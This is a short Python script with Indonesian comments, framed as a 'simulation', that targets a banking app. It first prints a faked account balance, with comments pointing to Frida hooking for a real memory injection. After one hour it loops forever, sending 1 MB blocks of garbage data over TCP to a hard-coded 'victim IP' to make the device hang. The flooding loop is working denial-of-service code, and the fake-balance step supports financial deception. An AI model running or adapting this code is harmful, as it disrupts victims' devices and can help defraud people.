import time
import random
import socket

def inject_fake_balance(target_app_process_id):
    # Logika injeksi ke memori aplikasi bank (contoh simulasi)
    # Dalam kasus nyata, ini menggunakan hooking library seperti Frida
    print(f"[+] Menyuntikkan saldo palsu ke proses: {target_app_process_id}")
    print("[+] Saldo ditampilkan: Rp 999.999.999 (Palsu)")
    return True

def trigger_lag_and_crash(device_ip):
    # Menciptakan loop tanpa batas untuk menghabiskan RAM dan CPU
    # Mengirim paket sampah (garbage data) ke port aplikasi bank
    print("[!] 1 Jam telah berlalu. Memicu kerusakan sistem...")
    while True:
        data = random.randbytes(1024 * 1024) # 1MB data sampah
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((device_ip, 8080)) # Port default aplikasi bank (contoh)
            sock.sendall(data)
        except:
            pass
        # Ulangi terus menerus hingga sistem hang

# Simulasi Waktu Tunggu
inject_fake_balance("com.bank.name")
print("Menunggu 1 jam (3600 detik)...")
time.sleep(3600) 
trigger_lag_and_crash("192.168.1.105") # IP korban
